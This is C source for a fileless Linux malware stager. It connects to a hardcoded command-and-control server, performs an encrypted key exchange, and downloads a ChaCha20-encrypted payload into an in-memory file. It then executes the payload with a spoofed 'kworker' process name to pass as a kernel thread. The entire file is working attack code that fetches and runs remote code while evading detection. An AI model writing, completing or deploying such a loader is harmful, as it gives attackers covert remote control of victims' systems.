#include "syscalls.h"
#include <tweetnacl.h>

#define AF_INET 2
#define SOCK_STREAM 1
#define IPPROTO_TCP 6
#define MFD_CLOEXEC 0x0001
#define AT_EMPTY_PATH 0x1000

// Hardcoded C2: 47.89.245.3:8080 (0x901F)
// These can be overridden by -D flags during compilation
#ifndef C2_IP
#define C2_IP 0x03F5592F
#endif
#ifndef C2_PORT
#define C2_PORT 0x901F
#endif

struct sockaddr_in {
    unsigned short sin_family;
    unsigned short sin_port;
    unsigned int sin_addr;
    unsigned char sin_zero[8];
};

void *my_memset(void *s, int c, size_t n) {
    unsigned char *p = s;
    while (n--) *p++ = (unsigned char)c;
    return s;
}

// Entry point
__attribute__((section(".text.entry")))
void _start() {
    // 1. Socket
    int sockfd = sys_socket(AF_INET, SOCK_STREAM, 0);
    if (sockfd < 0) sys_exit(1);

    struct sockaddr_in addr;
    my_memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = C2_PORT;
    addr.sin_addr = C2_IP;

    // 2. Connect
    if (sys_connect(sockfd, &addr, sizeof(addr)) < 0) sys_exit(2);

    // 3. ECDH Handshake
    unsigned char pk[32], sk[32];
    unsigned char server_pk[32];
    unsigned char shared_secret[32];
    unsigned char nonce[8];
    unsigned char base_point[32] = {9};

    // Generate Keypair (Insecure PRNG for PoC: Time + Pid?)
    // Using /dev/urandom via syscall
    int randfd = (int)syscall2(2, (long)"/dev/urandom", 0); // SYS_open
    if (randfd > 0) {
        if (sys_read(randfd, sk, 32) != 32) {
            sys_close(randfd);
            sys_exit(99); // Fail secure
        }
        sys_close(randfd);
    } else {
        sys_exit(99); // Fail secure if no entropy source
    }
    crypto_scalarmult(pk, sk, base_point);

    // Send Client PK
    sys_write(sockfd, pk, 32);

    // Receive Server PK & Nonce
    if (sys_read(sockfd, server_pk, 32) != 32) sys_exit(3);
    if (sys_read(sockfd, nonce, 8) != 8) sys_exit(4);

    // Compute Secret
    crypto_scalarmult(shared_secret, sk, server_pk);

    // 4. Receive Payload Size (4 bytes, Encrypted)
    unsigned char size_buf[4];
    if (sys_read(sockfd, size_buf, 4) != 4) sys_exit(5);

    // Decrypt Size (Counter 0)
    // We decrypt in place. Note: block size is 64.
    // To decrypt just 4 bytes, we generate block 0 and XOR.
    // crypto_stream_chacha20_xor(out, in, len, nonce, key, counter)
    crypto_stream_chacha20_xor(size_buf, size_buf, 4, nonce, shared_secret, 0);

    unsigned int payload_size = *(unsigned int*)size_buf;
    if (payload_size == 0 || payload_size > 100*1024*1024) sys_exit(6); // Sanity check

    // 5. Create Memfd
    int mfd = sys_memfd_create("kworker/u16:0", MFD_CLOEXEC);
    if (mfd < 0) sys_exit(7);

    // 6. Download Loop
    unsigned char buffer[4096];
    size_t total_read = 0;

    // We already consumed 4 bytes of keystream block 0.
    // However, for simplicity, let's assume the server resets the counter
    // or we just continue.
    // The server implementation must match this.
    // Server: Encrypts 4 bytes Size (Counter 0). Then Encrypts Payload (Counter 1? Or continues stream?)
    // Stream continues. So bytes 4..63 of block 0 are next.
    // If I used `crypto_stream_chacha20_xor` for 4 bytes, it advanced internal state?
    // No, my implementation is stateless.
    // So next byte is offset 4 of block 0.

    // To simplify:
    // We will track absolute offset in the stream.
    size_t stream_offset = 4;

    while (total_read < payload_size) {
        size_t to_read = payload_size - total_read;
        if (to_read > sizeof(buffer)) to_read = sizeof(buffer);

        long n = sys_read(sockfd, buffer, to_read);
        if (n <= 0) break;

        // Decrypt chunk
        // We need to generate keystream starting at stream_offset.
        // Calculate block index and offset within block.
        size_t block_idx = stream_offset / 64;
        size_t block_off = stream_offset % 64;

        // My function `crypto_stream_chacha20_xor` takes a counter (block index).
        // But it assumes we start at offset 0 of that block if we pass `m` (message).
        // If we have an offset, we must handle it.

        // Strategy: Generate keystream blocks into a temp buffer and XOR manually?
        // Or use the function if aligned.

        // Since we read arbitrary chunks, alignment is tricky.
        // Let's do manual keystream generation.

        unsigned char keyblock[64];
        for (size_t i = 0; i < n; i++) {
            if ((stream_offset % 64) == 0 || i == 0) {
                // Generate new block if needed
                crypto_stream_chacha20_xor(keyblock, 0, 64, nonce, shared_secret, stream_offset / 64);
            }
            buffer[i] ^= keyblock[stream_offset % 64];
            stream_offset++;
        }

        sys_write(mfd, buffer, n);
        total_read += n;
    }

    // 7. Execute
    // execveat(mfd, "", argv, envp, AT_EMPTY_PATH)
    // Args for spoofing
    char *argv[] = { "kworker/u16:0", NULL }; // Spoofed argv[0]
    char *envp[] = { "PATH=/usr/sbin:/usr/bin:/sbin:/bin", "TERM=linux", NULL };

    sys_execveat(mfd, "", argv, envp, AT_EMPTY_PATH);

    // If we return, exec failed
    sys_exit(8);
}
